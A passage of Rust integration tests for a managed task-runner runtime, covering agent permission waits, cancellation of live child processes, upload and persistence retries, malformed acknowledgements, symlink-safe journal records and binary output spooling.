                    return (500, json!({"ok": false, "error": "retry"}));
                }
                *resolved_h.lock().unwrap() = true;
                (200, pending_permission_reply(body))
            }
            "/api/endpoints/worker/complete" => {
                completed_h.lock().unwrap().push(body.clone());
                (200, ack_view(body, "cap.agent"))
            }
            _ => (404, json!({"ok": false})),
        }
    }));
    config.server_origin = server.origin.clone();

    let executor = Rc::new(FakeAgentExecutor {
        permission_reply: Arc::new(Mutex::new(None)),
        prompt_seen: Arc::new(Mutex::new(None)),
        cwd_seen: Arc::new(Mutex::new(None)),
        progress_seen: Arc::new(Mutex::new(Vec::new())),
        stop_reason: "end_turn",
        cleanup_complete: true,
    });
    let runtime =
        runtime(dir.path(), &config).with_agent_directory(Rc::new(FakeDirectory { executor }));
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;

    let hits = permission_hits.lock().unwrap();
    assert!(hits.len() >= 2, "the failed request must retry");
    assert_eq!(hits[0]["permissionId"], hits[1]["permissionId"]);
    assert_eq!(completed.lock().unwrap()[0]["state"], json!("succeeded"));
}

/// Stopped admission while an Agent waits for permission: the resolution is
/// still accepted and the task drains to a normal shutdown.
#[tokio::test]
async fn managed_stop_drains_agent_permission_wait() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.agent_profiles = vec![ManagedAgentSpec {
        capability_id: "cap.agent".to_string(),
        profile_id: "profile.fake".to_string(),
        label: "Fake Agent".to_string(),
        revision: 1,
        enabled: true,
    }];
    let permission_request = Arc::new(Mutex::new(Option::<Value>::None));
    let permission_h = permission_request.clone();
    let resolve = Arc::new(Mutex::new(false));
    let resolve_h = resolve.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let polls = Arc::new(Mutex::new(0usize));
    let polls_h = polls.clone();
    let mut a = assignment(json!({"prompt": "do work"}));
    a.capability_id = "cap.agent".to_string();
    let assignment_json = serde_json::to_value(a).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| {
        match path {
            "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
            "/api/endpoints/worker/poll" => {
                *polls_h.lock().unwrap() += 1;
                let n = *polls_h.lock().unwrap();
                let assignments = if n == 1 {
                    vec![assignment_json.clone()]
                } else {
                    vec![]
                };
                let permission_id = permission_h
                    .lock()
                    .unwrap()
                    .as_ref()
                    .and_then(|p| p["permissionId"].as_str().map(str::to_string));
                let acknowledged: Vec<String> = body["acknowledgedPermissionIds"]
                    .as_array()
                    .map(|a| {
                        a.iter()
                            .filter_map(|v| v.as_str().map(str::to_string))
                            .collect()
                    })
                    .unwrap_or_default();
                // Resolution arrives only after the test enables it —
                // the stop is requested while the Agent is waiting.
                let resolutions = match (permission_id, *resolve_h.lock().unwrap()) {
                    (Some(id), true) if !acknowledged.contains(&id) => vec![json!({
                        "permissionId": id,
                        "taskId": "task_00000000000000000001",
                        "leaseId": "lease_00000000000000000001",
                        "leaseSeq": 1,
                        "resolution": {"selectedOptionId": "allow"},
                    })],
                    _ => vec![],
                };
                (
                    200,
                    poll_body(json!(assignments), json!([]), json!(resolutions)),
                )
            }
            "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
            "/api/endpoints/worker/event" => {
                (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
            }
            "/api/endpoints/worker/permission" => {
                *permission_h.lock().unwrap() = Some(body.clone());
                (200, pending_permission_reply(body))
            }
            "/api/endpoints/worker/complete" => {
                completed_h.lock().unwrap().push(body.clone());
                (200, ack_view(body, "cap.agent"))
            }
            _ => (404, json!({"ok": false})),
        }
    }));
    config.server_origin = server.origin.clone();

    let executor = Rc::new(FakeAgentExecutor {
        permission_reply: Arc::new(Mutex::new(None)),
        prompt_seen: Arc::new(Mutex::new(None)),
        cwd_seen: Arc::new(Mutex::new(None)),
        progress_seen: Arc::new(Mutex::new(Vec::new())),
        stop_reason: "end_turn",
        cleanup_complete: true,
    });
    let runtime =
        runtime(dir.path(), &config).with_agent_directory(Rc::new(FakeDirectory { executor }));
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if permission_request.lock().unwrap().is_some() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            // Stop while the Agent is parked on the permission wait.
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            *resolve.lock().unwrap() = true;
            handle.await.unwrap().unwrap();
        })
        .await;

    // The waiting task drained normally into a durable outcome — pending
    // upload state is valid after shutdown.
    let record = load_record(dir.path(), "task_00000000000000000001")
        .unwrap()
        .unwrap();
    assert_eq!(
        record.outcome.as_ref().unwrap().state,
        ManagedTaskOutcomeState::Succeeded
    );
}

/// Live command cancellation kills the real descendant tree before the
/// Cancelled completion is reported.
#[cfg(unix)]
#[tokio::test]
async fn managed_cancel_live_child_kills_descendant() {
    let dir = tempfile::tempdir().unwrap();
    let pid_file = dir.path().join("descendant.pid");
    let mut config = config_at(dir.path(), "");
    let mut spec = command_spec("tree");
    spec.working_dir = Some(dir.path().to_string_lossy().into_owned());
    spec.env.insert(
        "MANAGED_PID_FILE".to_string(),
        pid_file.display().to_string(),
    );
    config.commands = vec![spec];

    let can_cancel = Arc::new(Mutex::new(false));
    let can_cancel_h = can_cancel.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let polls = Arc::new(Mutex::new(0usize));
    let polls_h = polls.clone();
    let assignment_json = serde_json::to_value(assignment(json!({"x": 1}))).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            *polls_h.lock().unwrap() += 1;
            let n = *polls_h.lock().unwrap();
            let assignments = if n == 1 {
                vec![assignment_json.clone()]
            } else {
                vec![]
            };
            let controls = if *can_cancel_h.lock().unwrap() {
                vec![json!({
                    "type": "cancel",
                    "taskId": "task_00000000000000000001",
                    "leaseId": "lease_00000000000000000001",
                    "leaseSeq": 1,
                })]
            } else {
                vec![]
            };
            (
                200,
                poll_body(json!(assignments), json!(controls), json!([])),
            )
        }
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/event" => {
            (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
        }
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.child"))
        }
        _ => (404, json!({"ok": false})),
    }));
    config.server_origin = server.origin.clone();

    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            // Wait for the live descendant, then cancel.
            for _ in 0..800 {
                if pid_file.exists() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            assert!(pid_file.exists(), "the descendant must be running");
            let pid: i32 = std::fs::read_to_string(&pid_file)
                .unwrap()
                .trim()
                .parse()
                .unwrap();
            *can_cancel.lock().unwrap() = true;
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            let outcomes = completed.lock().unwrap().clone();
            assert_eq!(outcomes.len(), 1);
            assert_eq!(outcomes[0]["state"], json!("cancelled"));
            // The descendant is gone BEFORE the cancelled completion.
            let alive = unsafe { libc::kill(pid, 0) } == 0;
            assert!(!alive, "descendant {pid} must be terminated");
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
}

/// Cancellation racing in after spool preparation but before the spawn
/// prevents the effect entirely — the child never writes its marker.
#[tokio::test]
async fn managed_cancel_before_spawn_prevents_effect() {
    let dir = tempfile::tempdir().unwrap();
    let marker = dir.path().join("child.marker");
    let mut config = config_at(dir.path(), "");
    let mut spec = command_spec("marker");
    spec.working_dir = Some(dir.path().to_string_lossy().into_owned());
    spec.env.insert(
        "MANAGED_MARKER_PATH".to_string(),
        marker.display().to_string(),
    );
    config.commands = vec![spec];

    let hooks = super::test_hooks::install(dir.path(), "task_00000000000000000001");
    let (hit_rx, gate_tx) = hooks.gate_spawn();
    let cancelled = hooks.cancel_seen.listen();

    let can_cancel = Arc::new(Mutex::new(false));
    let can_cancel_h = can_cancel.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let polls = Arc::new(Mutex::new(0usize));
    let polls_h = polls.clone();
    let assignment_json = serde_json::to_value(assignment(json!({"x": 1}))).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            *polls_h.lock().unwrap() += 1;
            let n = *polls_h.lock().unwrap();
            let assignments = if n == 1 {
                vec![assignment_json.clone()]
            } else {
                vec![]
            };
            let controls = if *can_cancel_h.lock().unwrap() {
                vec![json!({
                    "type": "cancel",
                    "taskId": "task_00000000000000000001",
                    "leaseId": "lease_00000000000000000001",
                    "leaseSeq": 1,
                })]
            } else {
                vec![]
            };
            (
                200,
                poll_body(json!(assignments), json!(controls), json!([])),
            )
        }
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/event" => {
            (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
        }
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.child"))
        }
        _ => (404, json!({"ok": false})),
    }));
    config.server_origin = server.origin.clone();

    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            // Deterministic: the task is parked exactly at the pre-spawn
            // cancel check — the control is delivered while parked.
            tokio::time::timeout(std::time::Duration::from_secs(8), hit_rx)
                .await
                .unwrap()
                .unwrap();
            *can_cancel.lock().unwrap() = true;
            // give the poll loop one beat to deliver the control
            tokio::time::timeout(std::time::Duration::from_secs(8), cancelled)
                .await
                .unwrap()
                .unwrap();
            let _ = gate_tx.send(());
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;

    assert!(!marker.exists(), "the effect must never have started");
    let outcomes = completed.lock().unwrap();
    assert_eq!(outcomes.len(), 1);
    assert_eq!(outcomes[0]["state"], json!("cancelled"));
}

/// A withheld uploader reply blocks neither control polling nor durable
/// result persistence.
#[tokio::test]
async fn managed_withheld_upload_does_not_block_polling_or_persistence() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("cat")];
    let release = Arc::new((Mutex::new(false), std::sync::Condvar::new()));
    let release_h = release.clone();
    let progress_hits = Arc::new(Mutex::new(0usize));
    let progress_h = progress_hits.clone();
    let assignment_json = serde_json::to_value(assignment(json!({"x": 1}))).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| {
        match path {
            "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
            "/api/endpoints/worker/poll" => {
                let assignments = match body["batchSize"].as_u64() {
                    Some(0) => vec![],
                    _ => vec![assignment_json.clone()],
                };
                (200, poll_body(json!(assignments), json!([]), json!([])))
            }
            "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
            "/api/endpoints/worker/event" => {
                *progress_h.lock().unwrap() += 1;
                (200, json!({"ok": true}))
            }
            "/api/endpoints/worker/complete" => {
                // Withheld until the test releases it.
                let (lock, cond) = &*release_h;
                let mut released = lock.lock().unwrap();
                while !*released {
                    released = cond.wait(released).unwrap();
                }
                (200, ack_view(body, "cap.child"))
            }
            _ => (404, json!({"ok": false})),
        }
    }));
    config.server_origin = server.origin.clone();

    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            // The durable outcome lands even while the upload is withheld.
            let mut resolved = false;
            for _ in 0..800 {
                if let Ok(Some(record)) = load_record(dir.path(), "task_00000000000000000001") {
                    if record.state == "resolved" {
                        resolved = true;
                        break;
                    }
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            assert!(resolved, "the durable outcome must persist while held");
            // Control polling and heartbeats continue meanwhile.
            assert!(server.hits("/api/endpoints/worker/poll").len() >= 2);
            assert!(*progress_hits.lock().unwrap() >= 1);
            {
                let (lock, cond) = &*release;
                *lock.lock().unwrap() = true;
                cond.notify_all();
            }
            for _ in 0..800 {
                if let Ok(Some(record)) = load_record(dir.path(), "task_00000000000000000001") {
                    if record.state == "uploaded" {
                        break;
                    }
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
    let record = load_record(dir.path(), "task_00000000000000000001")
        .unwrap()
        .unwrap();
    assert_eq!(record.state, "uploaded");
}

/// An injected outcome-write failure preserves the already-computed result:
/// only the local write retries — the effect never re-runs.
#[tokio::test]
async fn managed_outcome_write_failure_preserves_result() {
    let dir = tempfile::tempdir().unwrap();
    let marker = dir.path().join("runs.marker");
    let mut config = config_at(dir.path(), "");
    let mut spec = command_spec("marker");
    spec.working_dir = Some(dir.path().to_string_lossy().into_owned());
    spec.env.insert(
        "MANAGED_MARKER_PATH".to_string(),
        marker.display().to_string(),
    );
    config.commands = vec![spec];
    let hooks = super::test_hooks::install(dir.path(), "task_00000000000000000001");
    hooks.outcome_write.fail_next(1);

    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let assignment_json = serde_json::to_value(assignment(json!({"x": 1}))).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            let assignments = match body["batchSize"].as_u64() {
                Some(0) => vec![],
                _ => vec![assignment_json.clone()],
            };
            (200, poll_body(json!(assignments), json!([]), json!([])))
        }
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/event" => {
            (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
        }
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.child"))
        }
        _ => (404, json!({"ok": false})),
    }));
    config.server_origin = server.origin.clone();

    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
    let outcomes = completed.lock().unwrap();
    assert_eq!(outcomes.len(), 1);
    assert_eq!(outcomes[0]["state"], json!("succeeded"));
    // The effect ran exactly once despite the injected write failure.
    assert_eq!(std::fs::read_to_string(&marker).unwrap(), "ran\n");
    assert_eq!(
        hooks
            .outcome_write
            .observed
            .load(std::sync::atomic::Ordering::SeqCst),
        1
    );
}

/// A failed uploaded-marker write retries only the local mark — the known
/// successful result is never uploaded twice.
#[tokio::test]
async fn managed_uploaded_mark_failure_retries_without_second_upload() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("cat")];
    let hooks = super::test_hooks::install(dir.path(), "task_00000000000000000001");
    hooks.upload_mark.fail_next(1);

    let completes = Arc::new(Mutex::new(0usize));
    let completes_h = completes.clone();
    let assignment_json = serde_json::to_value(assignment(json!({"x": 1}))).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            let assignments = match body["batchSize"].as_u64() {
                Some(0) => vec![],
                _ => vec![assignment_json.clone()],
            };
            (200, poll_body(json!(assignments), json!([]), json!([])))
        }
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/event" => {
            (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
        }
        "/api/endpoints/worker/complete" => {
            *completes_h.lock().unwrap() += 1;
            (200, ack_view(body, "cap.child"))
        }
        _ => (404, json!({"ok": false})),
    }));
    config.server_origin = server.origin.clone();

    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if let Ok(Some(record)) = load_record(dir.path(), "task_00000000000000000001") {
                    if record.state == "uploaded" {
                        break;
                    }
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
    assert_eq!(*completes.lock().unwrap(), 1, "no second network upload");
    assert_eq!(
        hooks
            .upload_mark
            .observed
            .load(std::sync::atomic::Ordering::SeqCst),
        1
    );
    let record = load_record(dir.path(), "task_00000000000000000001")
        .unwrap()
        .unwrap();
    assert_eq!(record.state, "uploaded");
}

/// Two actual ManagedRuntime constructors contend for the same owner lock —
/// the second is refused with managed_runtime_busy.
#[test]
fn managed_two_runtime_constructors_contend() {
    let dir = tempfile::tempdir().unwrap();
    let config = config_at(dir.path(), "http://127.0.0.1:9");
    let first = ManagedRuntime::new_development(
        dir.path(),
        config.clone(),
        "mdc_0123456789abcdef0123456789abcdef",
    )
    .unwrap();
    let second =
        ManagedRuntime::new_development(dir.path(), config, "mdc_0123456789abcdef0123456789abcdef");
    match second {
        Err(error) => assert_eq!(error.code, "managed_runtime_busy"),
        Ok(_) => panic!("a second runtime must not own the device state"),
    }
    drop(first);
}

/// A malformed canonical acknowledgement — a required nullable field
/// missing — is not an ACK and keeps the outcome pending.
#[tokio::test]
async fn managed_malformed_completion_ack_stays_pending() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("cat")];
    let completes = Arc::new(Mutex::new(0usize));
    let completes_h = completes.clone();
    let assignment_json = serde_json::to_value(assignment(json!({"x": 1}))).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| {
        match path {
            "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
            "/api/endpoints/worker/poll" => {
                let assignments = match body["batchSize"].as_u64() {
                    Some(0) => vec![],
                    _ => vec![assignment_json.clone()],
                };
                (200, poll_body(json!(assignments), json!([]), json!([])))
            }
            "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
            "/api/endpoints/worker/event" => {
                (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
            }
            "/api/endpoints/worker/complete" => {
                *completes_h.lock().unwrap() += 1;
                let mut ack = ack_view(body, "cap.child");
                // Remove a required nullable field — malformed ACK.
                ack["task"].as_object_mut().unwrap().remove("result");
                (200, ack)
            }
            _ => (404, json!({"ok": false})),
        }
    }));
    config.server_origin = server.origin.clone();

    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..400 {
                if let Ok(Some(record)) = load_record(dir.path(), "task_00000000000000000001") {
                    if record.state == "resolved" {
                        break;
                    }
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            // It stays resolved-pending, never marked uploaded.
            tokio::time::sleep(std::time::Duration::from_millis(100)).await;
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
    assert!(*completes.lock().unwrap() >= 1);
    let record = load_record(dir.path(), "task_00000000000000000001")
        .unwrap()
        .unwrap();
    assert_eq!(record.state, "resolved");
}

/// A symlinked journal record path fails closed and the outside sentinel
/// is preserved untouched.
#[test]
fn managed_symlink_journal_record_fails_closed_preserving_target() {
    let dir = tempfile::tempdir().unwrap();
    let a = assignment(json!({"x": 1}));
    super::journal::accept(dir.path(), &a).unwrap();
    let record_path = managed_dir(dir.path()).join("journal").join(format!(
        "{}.json",
        crate::b64::b64u_encode(a.task_id.as_bytes())
    ));
    let outside = dir.path().join("outside.txt");
    std::fs::write(&outside, "sentinel").unwrap();
    std::fs::remove_file(&record_path).unwrap();
    if !try_symlink_file(&outside, &record_path) {
        return;
    }
    assert!(load_record(dir.path(), &a.task_id).is_err());
    assert_eq!(std::fs::read_to_string(&outside).unwrap(), "sentinel");
}

/// Binary spool output: raw bytes intact via chunk reads; the preview is
/// lossy-rendered within its byte budget — never lossily conflated with
/// raw truncation.
#[tokio::test]
async fn managed_binary_output_spool_and_lossy_preview() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.commands = vec![command_spec("binary")];
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let assignment_json = serde_json::to_value(assignment(json!({"x": 1}))).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            let assignments = match body["batchSize"].as_u64() {
                Some(0) => vec![],
                _ => vec![assignment_json.clone()],
            };
            (200, poll_body(json!(assignments), json!([]), json!([])))
        }
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/event" => {
            (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
        }
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.child"))
        }
        _ => (404, json!({"ok": false})),
    }));
    config.server_origin = server.origin.clone();
    let runtime = runtime(dir.path(), &config);
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
    let outcome = completed.lock().unwrap()[0].clone();
    assert_eq!(outcome["state"], json!("succeeded"));
    assert_eq!(outcome["result"]["stdout"]["lossy"], json!(true));
    assert_eq!(outcome["result"]["stdout"]["truncated"], json!(false));
    // Byte-exact chunk reads recover the raw bytes.
    let chunk = read_task_output(
        dir.path(),
        "task_00000000000000000001",
        ManagedOutputStream::Stdout,
        0,
        65_536,
    )
    .unwrap();
    assert!(
        chunk
            .bytes
            .windows(7)
            .any(|w| w == [0xFF, 0xFE, 0x61, 0xE2, 0x82, 0xAC, 0xFF]),
        "the raw spool must carry the exact binary output"
    );
    // Missing output at offset > 0 is a range error, not an empty chunk.
    assert!(read_task_output(
        dir.path(),
        "task_00000000000000000001",
        ManagedOutputStream::Stderr,
        7,
        1024,
    )
    .is_err());
}

/// A `cancelled` provider stop reason without cleanup evidence is Unknown —
/// never a false Cancelled.
#[tokio::test]
async fn managed_agent_cancelled_without_cleanup_is_unknown() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.agent_profiles = vec![ManagedAgentSpec {
        capability_id: "cap.agent".to_string(),
        profile_id: "profile.fake".to_string(),
        label: "Fake Agent".to_string(),
        revision: 1,
        enabled: true,
    }];
    let polls = Arc::new(Mutex::new(0usize));
    let polls_h = polls.clone();
    let permission_request = Arc::new(Mutex::new(Option::<Value>::None));
    let permission_h = permission_request.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let mut a = assignment(json!({"prompt": "do work"}));
    a.capability_id = "cap.agent".to_string();
    let assignment_json = serde_json::to_value(a).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| match path {
        "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
        "/api/endpoints/worker/poll" => {
            *polls_h.lock().unwrap() += 1;
            let n = *polls_h.lock().unwrap();
            let assignments = if n == 1 {
                vec![assignment_json.clone()]
            } else {
                vec![]
            };
            let permission_id = permission_h
                .lock()
                .unwrap()
                .as_ref()
                .and_then(|p| p["permissionId"].as_str().map(str::to_string));
            let acknowledged: Vec<String> = body["acknowledgedPermissionIds"]
                .as_array()
                .map(|a| {
                    a.iter()
                        .filter_map(|v| v.as_str().map(str::to_string))
                        .collect()
                })
                .unwrap_or_default();
            let resolutions = match permission_id {
                Some(id) if !acknowledged.contains(&id) => vec![json!({
                    "permissionId": id,
                    "taskId": "task_00000000000000000001",
                    "leaseId": "lease_00000000000000000001",
                    "leaseSeq": 1,
                    "resolution": {"selectedOptionId": "allow"},
                })],
                _ => vec![],
            };
            (
                200,
                poll_body(json!(assignments), json!([]), json!(resolutions)),
            )
        }
        "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
        "/api/endpoints/worker/event" => {
            (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
        }
        "/api/endpoints/worker/permission" => {
            *permission_h.lock().unwrap() = Some(body.clone());
            (200, pending_permission_reply(body))
        }
        "/api/endpoints/worker/complete" => {
            completed_h.lock().unwrap().push(body.clone());
            (200, ack_view(body, "cap.agent"))
        }
        _ => (404, json!({"ok": false})),
    }));
    config.server_origin = server.origin.clone();

    let executor = Rc::new(FakeAgentExecutor {
        permission_reply: Arc::new(Mutex::new(None)),
        prompt_seen: Arc::new(Mutex::new(None)),
        cwd_seen: Arc::new(Mutex::new(None)),
        progress_seen: Arc::new(Mutex::new(Vec::new())),
        stop_reason: "cancelled",
        cleanup_complete: false,
    });
    let runtime =
        runtime(dir.path(), &config).with_agent_directory(Rc::new(FakeDirectory { executor }));
    let stop = runtime.stop_handle();
    let local = tokio::task::LocalSet::new();
    local
        .run_until(async {
            let handle = tokio::task::spawn_local(async move { runtime.run().await });
            for _ in 0..800 {
                if !completed.lock().unwrap().is_empty() {
                    break;
                }
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            stop.store(true, std::sync::atomic::Ordering::SeqCst);
            handle.await.unwrap().unwrap();
        })
        .await;
    assert_eq!(completed.lock().unwrap()[0]["state"], json!("unknown"));
}

/// A normal completed Agent result survives a cancellation that races in
/// after completion.
#[tokio::test]
async fn managed_agent_result_survives_cancel_race() {
    let dir = tempfile::tempdir().unwrap();
    let mut config = config_at(dir.path(), "");
    config.agent_profiles = vec![ManagedAgentSpec {
        capability_id: "cap.agent".to_string(),
        profile_id: "profile.fake".to_string(),
        label: "Fake Agent".to_string(),
        revision: 1,
        enabled: true,
    }];
    let polls = Arc::new(Mutex::new(0usize));
    let polls_h = polls.clone();
    let permission_request = Arc::new(Mutex::new(Option::<Value>::None));
    let permission_h = permission_request.clone();
    let completed = Arc::new(Mutex::new(Vec::<Value>::new()));
    let completed_h = completed.clone();
    let mut a = assignment(json!({"prompt": "do work"}));
    a.capability_id = "cap.agent".to_string();
    let assignment_json = serde_json::to_value(a).unwrap();
    let server = FakeServer::start(Arc::new(move |path: &str, body: &Value| {
        match path {
            "/api/endpoints/worker/catalog" => (200, json!({"ok": true})),
            "/api/endpoints/worker/poll" => {
                *polls_h.lock().unwrap() += 1;
                let n = *polls_h.lock().unwrap();
                let assignments = if n == 1 {
                    vec![assignment_json.clone()]
                } else {
                    vec![]
                };
                // A cancel control arrives immediately — racing a turn that
                // already completed before the cancel could take effect.
                let controls = if n == 1 {
                    vec![json!({
                        "type": "cancel",
                        "taskId": "task_00000000000000000001",
                        "leaseId": "lease_00000000000000000001",
                        "leaseSeq": 1,
                    })]
                } else {
                    vec![]
                };
                let permission_id = permission_h
                    .lock()
                    .unwrap()
                    .as_ref()
                    .and_then(|p| p["permissionId"].as_str().map(str::to_string));
                let acknowledged: Vec<String> = body["acknowledgedPermissionIds"]
                    .as_array()
                    .map(|a| {
                        a.iter()
                            .filter_map(|v| v.as_str().map(str::to_string))
                            .collect()
                    })
                    .unwrap_or_default();
                let resolutions = match permission_id {
                    Some(id) if !acknowledged.contains(&id) => vec![json!({
                        "permissionId": id,
                        "taskId": "task_00000000000000000001",
                        "leaseId": "lease_00000000000000000001",
                        "leaseSeq": 1,
                        "resolution": {"selectedOptionId": "allow"},
                    })],
                    _ => vec![],
                };
                (
                    200,
                    poll_body(json!(assignments), json!(controls), json!(resolutions)),
                )
            }
            "/api/endpoints/worker/start" => (200, start_ok("task_00000000000000000001")),
            "/api/endpoints/worker/event" => {
                (200, json!({"taskId":"mtask_0","accepted":1,"lastSeq":1}))
            }
            "/api/endpoints/worker/permission" => {
                *permission_h.lock().unwrap() = Some(body.clone());
                (200, pending_permission_reply(body))
            }
            "/api/endpoints/worker/complete" => {
                completed_h.lock().unwrap().push(body.clone());
                (200, ack_view(body, "cap.agent"))
            }
